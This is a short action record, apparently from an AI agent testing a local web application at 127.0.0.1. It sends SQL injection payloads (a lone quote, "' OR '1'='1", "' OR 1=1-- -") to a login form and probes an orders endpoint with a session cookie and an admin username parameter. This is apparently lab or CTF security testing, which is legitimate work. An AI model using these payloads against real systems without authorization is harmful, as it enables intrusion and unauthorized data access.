# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"sqli_step1_quote","params":{"form":{"username":"test'"},"method":"POST","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33047/"},"reason":"第一步登录单引号探测 SQL 注入","tool_name":"do_http_request"},{"identifier":"sqli_step1_or","params":{"form":{"username":"test' OR '1'='1"},"method":"POST","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33047/"},"reason":"布尔注入 payload","tool_name":"do_http_request"},{"identifier":"sqli_step1_comment","params":{"form":{"username":"' OR 1=1-- -"},"method":"POST","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33047/"},"reason":"注释截断 payload","tool_name":"do_http_request"},{"identifier":"orders_username_param","params":{"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxMDAzMn0.axJXqg.Lv1wGYEvia5B3OGe_iulIdMyOG8"},"max-body-size":600,"redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33047/orders?username=admin"},"reason":"测试 /orders 是否接受 username 查询参数","tool_name":"do_http_request"}]}
```

